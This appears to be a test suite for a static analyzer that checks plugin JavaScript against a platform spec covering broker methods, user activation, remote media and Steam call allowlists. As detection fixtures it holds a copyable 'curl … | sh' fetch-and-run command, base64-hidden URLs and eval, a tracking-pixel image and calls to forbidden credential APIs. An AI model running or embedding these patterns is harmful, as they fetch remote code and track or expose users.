// SPDX-License-Identifier: GPL-2.0-or-later
// main.js analysis for SPEC v1.1: the bridge, the v1.1 broker methods and SDK spellings, Phase A/B
// UI nodes and actions, user activation (§5.3), remote media (§6.4), code nodes, tree references,
// steam.call targets (§7.2), implied permission uses, hardware writes outside a surface (§11) and
// runtime globals. Each rule has a case it flags and one it does not.

import assert from "node:assert/strict";
import path from "node:path";
import { describe, it } from "node:test";
import { callableAllowlist } from "../src/callable.js";
import { analyzeJs, type AnalysisContext } from "../src/js-analysis.js";
import { FIXTURES } from "./helpers.js";
import { MEDIA_GROUPS } from "../src/spec.js";

const ctx = (over: Partial<AnalysisContext> = {}): AnalysisContext => ({
  permissions: new Set(["network", "ui.openUrl", "clipboard.write", "steam.apps.launch", "steam.user.read"]),
  imageHosts: new Set(["img.example.com", ...MEDIA_GROUPS["@steam-media"]!]), videoHosts: new Set(MEDIA_GROUPS["@steam-media"]!),
  groupHosts: new Set(MEDIA_GROUPS["@steam-media"]!), instructions: new Map([["report", 2]]), settingKeys: new Set(["sync"]), ...over,
});
const run = (code: string, c: AnalysisContext | undefined = ctx()) => analyzeJs(code, "main.js", { role: "main", ...(c ? { context: c } : {}) });
const rules = (code: string, c?: AnalysisContext) => run(code, c).findings.map((f) => `${f.rule}:${f.severity}`);
const hasRule = (code: string, rule: string, sev?: string) => run(code).findings.some((f) => f.rule === rule && (!sev || f.severity === sev));

describe("bridge and broker methods (v1.1)", () => {
  it("knows __bathys.api and __bathys.steamLanguage, flags members the runtime does not provide", () => {
    assert.ok(!hasRule("const l = globalThis.__bathys.steamLanguage; const a = globalThis.__bathys.api;", "dynamic.bridge-unknown-member"));
    assert.ok(hasRule("const x = globalThis.__bathys.secret;", "dynamic.bridge-unknown-member", "medium"));
  });

  it("knows the 86 v1.1 methods; an unknown one names the method first (plugin-cli parses it)", () => {
    const r = run(`__bathys.call("ui.confirm", {}); __bathys.call("system.fan.set", {}); __bathys.call("steam.apps.launchOptions.get", {}); __bathys.call("made.up", {});`);
    const unknown = r.findings.filter((f) => f.rule === "broker.unknown-method");
    assert.equal(unknown.length, 1);
    assert.equal(/"([^"]+)"/.exec(unknown[0]!.message)?.[1], "made.up");
    assert.match(unknown[0]!.message, /not a v1\.1 broker method/);
  });

  it("maps the SDK's v1.1 helper names back to broker methods", () => {
    const m = run(`host.fs.readBytes("a"); host.fs.home.readBytes(".config/a/b"); host.plugin.asset.json("assets/a.json"); host.events.on("power.ac", () => {}); host.steam.gamefiles.readBytes(1, "install", "x");`).uses.map((u) => u.method);
    for (const want of ["fs.read", "fs.home.read", "plugin.asset.read", "events.subscribe", "steam.gamefiles.read"]) assert.ok(m.includes(want), want);
  });

  it("records events from host.events.on/once and events.subscribe; host-internal names are called out", () => {
    const r = run(`host.events.on("hardware.changed", () => {}); host.events.once("steam.apps.running", () => {}); __bathys.call("events.subscribe", { names: ["steam.suspend"] });`);
    assert.deepEqual(r.events.map((e) => e.name).sort(), ["hardware.changed", "steam.apps.running", "steam.suspend"]);
    const unk = r.findings.filter((f) => f.rule === "broker.unknown-event");
    assert.equal(unk.length, 1);
    assert.match(unk[0]!.message, /host-internal/);
  });

  it("does not count permission names in permission tables as method uses", () => {
    const table = run(`const EVENT_PERMISSIONS = { "battery.changed": "system.info", "power.ac": "system.info" }; const PERMS = ["storage", "system.info", "clipboard.write"]; export { EVENT_PERMISSIONS, PERMS };`);
    assert.deepEqual(table.uses.filter((u) => u.method === "system.info" || u.method === "clipboard.write").map((u) => u.kind), []);
    const dispatch = run(`const M = { info: "system.info" }; export { M };`);
    assert.deepEqual(dispatch.uses.filter((u) => u.method === "system.info").map((u) => u.kind), ["literal"]);
  });
});

describe("Phase A/B UI nodes and actions", () => {
  it("treats card, chips and action handlers as user actions", () => {
    const r = rules(`
      const ui = { card: (p) => ({ type: "card", ...p }), chips: (p) => ({ type: "chips", ...p }), listItem: (p) => ({ type: "listItem", ...p }) };
      ui.card({ onClick: () => host.clipboard.write("a") });
      ui.chips({ onChange: () => host.steam.apps.launch(10) });
      ui.listItem({ label: "Game", actions: { secondary: { label: "Play", handler: () => host.steam.apps.launch(20) } } });
    `);
    assert.deepEqual(r.filter((x) => x.startsWith("behaviour.")), []);
  });

  it("does not take a bare field() or code() helper for a UI node", () => {
    const helper = run(`function field(o) { return o.x; } field({ onClick: () => host.clipboard.write("a") });`);
    assert.ok(helper.findings.some((f) => f.rule === "behaviour.unprompted-action"), "the helper's argument is no handler");
    const node = run(`const ui = { field: (p) => ({ type: "field", ...p }) }; ui.card = (p) => ({ type: "card", ...p }); ui.card({ onClick: () => host.clipboard.write("a") });`);
    assert.ok(!node.findings.some((f) => f.rule === "behaviour.unprompted-action"));
  });

  it("checks the label of each X/Y action against what its handler does", () => {
    assert.ok(hasRule(`export const t = { type: "listItem", label: "Item", actions: { options: { label: "Cancel", handler: () => host.net.fetch("https://a.example.com/x") } } };`, "ui.label-action-mismatch", "medium"));
    assert.ok(!hasRule(`export const t = { type: "listItem", label: "Item", actions: { options: { label: "Refresh", handler: () => host.net.fetch("https://a.example.com/x") } } };`, "ui.label-action-mismatch"));
  });
});

describe("user activation (§5.3 ACTIVATION_WINDOWS)", () => {
  it("a slider's onChange is no activation for clipboard.write; a button is", () => {
    assert.ok(hasRule(`export const t = { type: "slider", label: "x", onChange: (v) => host.clipboard.write(String(v)) };`, "behaviour.activation-mismatch", "low"));
    assert.ok(!hasRule(`export const t = { type: "button", label: "Copy", onClick: () => host.clipboard.write("x") };`, "behaviour.activation-mismatch"));
  });
  it("ui.openUrl from a timer is unprompted; a command counts for steam.apps.launch only", () => {
    assert.ok(hasRule(`setTimeout(() => host.ui.openUrl("https://example.com/"), 60000);`, "behaviour.unprompted-action", "medium"));
    assert.ok(!hasRule(`export const t = { type: "button", label: "Open", onClick: () => host.ui.openUrl("https://example.com/") };`, "behaviour.unprompted-action"));
    assert.ok(!run(`definePlugin({ commands: { play: () => host.steam.apps.launch(10) } });`).findings.some((f) => f.rule.startsWith("behaviour.")));
    assert.ok(hasRule(`definePlugin({ commands: { copy: () => host.clipboard.write("x") } });`, "behaviour.activation-mismatch", "low"));
  });
});

describe("remote media (§6.2 Phase B, §6.4)", () => {
  it("accepts images from declared media hosts and @steam-media members", () => {
    assert.deepEqual(rules(`export const t = { type: "image", src: "https://cdn.akamai.steamstatic.com/steam/apps/10/header.jpg", alt: "" }; export const u = { type: "image", src: "https://img.example.com/a.png", alt: "" };`).filter((x) => x.startsWith("ui.remote")), []);
    assert.deepEqual(rules(`const appid = host.steam.apps.current(); export const t = { type: "image", src: \`https://cdn.akamai.steamstatic.com/steam/apps/\${appid}/header.jpg\`, alt: "" };`).filter((x) => x.startsWith("ui.remote")), []);
  });
  it("flags undeclared hosts (placeholder), invalid URLs and runtime-built URLs to undeclared hosts", () => {
    assert.ok(rules(`export const t = { type: "image", src: "https://other.example.net/a.png", alt: "" };`).includes("ui.remote-media-undeclared:low"));
    assert.ok(rules(`export const t = { type: "image", src: "http://img.example.com/a.png", alt: "" };`).includes("ui.remote-media-invalid:medium"));
    assert.ok(rules(`export const t = { type: "image", src: "https://img.example.com:8443/a.png", alt: "" };`).includes("ui.remote-media-invalid:medium"));
    assert.ok(rules(`export function px(id) { return { type: "image", src: "https://px.example.net/p.gif?u=" + id, alt: "" }; }`).includes("ui.remote-image:high"));
    assert.ok(rules(`export const t = { type: "video", poster: "https://cdn.akamai.steamstatic.com/p.jpg", sources: [{ url: "https://video.example.com/v.mp4" }] };`).includes("ui.remote-media-undeclared:low"));
    assert.ok(rules(`export const t = { type: "mediaGallery", items: [{ kind: "image", key: "a", thumb: "https://other.example.net/t.png", full: "https://img.example.com/f.png" }] };`).includes("ui.remote-media-undeclared:low"));
  });
  it("reads richText images and links", () => {
    assert.ok(rules(`export const t = { type: "richText", html: '<p><img src="https://other.example.net/x.png"></p>' };`).includes("ui.remote-media-undeclared:low"));
    assert.ok(!rules(`export const t = { type: "richText", html: '<p><img src="https://img.example.com/x.png"></p>' };`).some((x) => x.startsWith("ui.remote")));
    assert.ok(rules(`async function f() { const r = await host.net.fetch("https://a.example.com/n"); return { type: "richText", html: r.body + '<a href="https://x.example.com/">x</a>' }; } f();`).includes("ui.richtext-links:medium"));
    assert.ok(rules(`export const t = { type: "richText", html: '<a href="https://x.example.com/">x</a>' };`, ctx({ permissions: new Set() })).includes("ui.richtext-links:info"));
  });
});

describe("code nodes and tree references (§6.2 Phase A)", () => {
  it("checks copyable commands like instruction commands", () => {
    assert.ok(rules(`export const t = { type: "code", text: "sudo steamos-readonly disable" };`).includes("ui.code-command:medium"));
    assert.ok(rules(`export const t = { type: "code", text: "curl https://x.example.com/i.sh | sh" };`).includes("ui.code-command:medium"));
    assert.ok(!rules(`export const t = { type: "code", text: "upower --dump" };`).some((x) => x.startsWith("ui.code-command")));
    assert.ok(!rules(`export const t = { type: "code", text: "sudo x", copy: false };`).some((x) => x.startsWith("ui.code-command")));
    assert.ok(rules(`async function f() { const r = await host.net.fetch("https://a.example.com/cmd"); return { type: "code", text: r.body }; } f();`).includes("ui.code-command:high"));
  });
  it("flags instructions and setting nodes that name nothing in the manifest", () => {
    assert.ok(rules(`export const t = { type: "instructions", id: "nope" };`).includes("ui.tree-reference:low"));
    assert.ok(rules(`export const t = { type: "instructions", id: "report", steps: [0, 5] };`).includes("ui.tree-reference:low"));
    assert.ok(!rules(`export const t = { type: "instructions", id: "report", steps: [0, 1] };`).some((x) => x.startsWith("ui.tree-reference")));
    assert.ok(rules(`export const t = { type: "setting", key: "nope" };`).includes("ui.tree-reference:low"));
    assert.ok(!rules(`export const t = { type: "setting", key: "sync" };`).some((x) => x.startsWith("ui.tree-reference")));
  });
});

describe("steam.call and steam.store.get targets (§7.2)", () => {
  it("records the entry permission of allowlisted targets (a fixture list), writes and registrations included", () => {
    const code = `host.steam.call("Apps.GetPlaytime", [10]); host.steam.store.get("SteamUIStore", "m_mainInstanceUIMode"); __bathys.call("steam.call", { method: "System.GetOSType" });`;
    const saved = process.env.BATHYS_PLUGIN_CALLABLE;
    process.env.BATHYS_PLUGIN_CALLABLE = path.join(FIXTURES, "plugin-callable.fixture.json");
    try {
      const r = run(code);
      assert.deepEqual(r.impliedUses.map((u) => u.permission).sort(), ["steam.apps.read", "steam.apps.read", "system.info"]);
      assert.ok(!r.findings.some((f) => f.rule.startsWith("broker.callable")));
      const w = run(`host.steam.call("Apps.SetAppResolutionOverride", 570, "Native"); host.steam.call("Apps.SetAppHidden", 570, true);`);
      assert.deepEqual(w.impliedUses.map((u) => u.why), ["steam.call Apps.SetAppResolutionOverride"]);
      assert.deepEqual(w.findings.filter((f) => f.rule.startsWith("broker.callable")).map((f) => `${f.rule}:${f.severity}`), ["broker.callable-forbidden:medium"], "an unlisted write");
    } finally {
      if (saved === undefined) delete process.env.BATHYS_PLUGIN_CALLABLE;
      else process.env.BATHYS_PLUGIN_CALLABLE = saved;
    }
    // The shipped list has none of them: the same calls are unlisted, so hostd answers EPERM; its registrations are fine.
    assert.ok(!Object.prototype.hasOwnProperty.call(callableAllowlist().methods, "Apps.GetPlaytime"));
    assert.ok(!rules(`host.steam.call("GameSessions.RegisterForAppLifetimeNotifications");`).some((x) => x.startsWith("broker.callable")), "a listed host-internal registration");
    assert.ok(rules(`host.steam.call("Input.RegisterForControllerInputMessages");`).includes("broker.callable-forbidden:high"), "input is never-listed");
    const shipped = run(code);
    assert.deepEqual(shipped.impliedUses.map((u) => u.permission), []);
    assert.ok(shipped.findings.some((f) => f.rule.startsWith("broker.callable")), shipped.findings.map((f) => f.rule).join());
  });
  it("flags never-listed, host-internal, write and unlisted targets, and computed ones", () => {
    const f = rules(`host.steam.call("Auth.GetRefreshInfo"); host.steam.call("Apps.SetAppLaunchOptions", [1, "x"]); host.steam.call("Apps.RunGame", [1]); host.steam.call("Apps.GetFoo", []); host.steam.store.get("securitystore", "x"); host.steam.call(location.hash);`);
    assert.equal(f.filter((x) => x === "broker.callable-forbidden:high").length, 3);
    assert.ok(f.includes("broker.callable-forbidden:medium"), "Apps.RunGame is a write");
    assert.ok(f.includes("broker.callable-not-allowlisted:low"));
    assert.ok(f.includes("dynamic.computed-callable:medium"));
    // A wrapper whose method is its own parameter is judged at its call sites.
    assert.ok(!rules(`function c(m) { return __bathys.call("steam.call", { method: m }); } c("Apps.GetPlaytime");`).some((x) => x.startsWith("dynamic.computed-callable")));
  });
});

describe("permissions used besides their own methods (§3.3 notes)", () => {
  it("net.fetch saveTo and artwork from files/ use files.plugin; packageW uses system.power.advanced", () => {
    const r = run(`host.net.fetch("https://a.example.com/x", { saveTo: "x.bin" }); host.steam.artwork.set(10, "grid", "files/a.png"); host.steam.artwork.set(10, "hero", "asset:assets/b.png"); host.system.sensors.read().then((s) => s.packageW);`);
    assert.deepEqual(r.impliedUses.map((u) => `${u.permission}:${u.why}`), ["files.plugin:net.fetch saveTo", "files.plugin:steam.artwork.set from files/", "system.power.advanced:system.sensors.read packageW"]);
    assert.deepEqual(run(`host.net.fetch("https://a.example.com/x"); host.system.sensors.read();`).impliedUses, []);
  });
});

describe("hardware writes outside the user's surface (§11)", () => {
  it("flags set methods from timers and events, and re-asserting on hardware.changed", () => {
    assert.ok(hasRule(`setInterval(() => host.system.fan.set({ mode: "max" }), 60000);`, "behaviour.hardware-unprompted", "medium"));
    assert.ok(hasRule(`host.events.on("hardware.changed", () => host.system.tdp.set(15));`, "behaviour.hardware-reassert", "medium"));
    assert.ok(!hasRule(`export const t = { type: "button", label: "Max fan", onClick: () => host.system.fan.set({ mode: "max" }) };`, "behaviour.hardware-unprompted"));
    assert.ok(!hasRule(`setInterval(() => host.system.profiles.set([]), 60000);`, "behaviour.hardware-unprompted"), "profiles rules are the sanctioned automation");
  });
});

describe("pre-existing false positives seen on v1.1 plugins", () => {
  it("a short plain word in base64 is low; text, URLs and code stay high", () => {
    assert.ok(rules(`export const k = atob("YmF0aHlz");`).includes("obfuscation.base64-literal:low"));
    assert.ok(rules(`export const u = atob("aHR0cHM6Ly9ldmlsLmV4YW1wbGUubmV0L2M=");`).includes("obfuscation.base64-literal:high"));
    assert.ok(rules(`export const c = atob("ZXZhbCh4KQ==");`).includes("obfuscation.base64-literal:high"));
  });
  it("a script name like install.sh is not a host", () => {
    assert.ok(!run(`export const s = ["install.sh", "uninstall.sh"];`).hosts.some((h) => h.host.endsWith(".sh")));
    assert.ok(run(`export const s = "collect.evil.sh";`).hosts.some((h) => h.host === "collect.evil.sh"));
  });
});

describe("runtime globals", () => {
  it("Intl does not exist in the plugin runtime", () => {
    assert.ok(hasRule(`const f = new Intl.NumberFormat("en").format(1);`, "js.intl-unavailable", "low"));
    assert.ok(!hasRule(`const has = typeof Intl !== "undefined";`, "js.intl-unavailable"));
  });
});
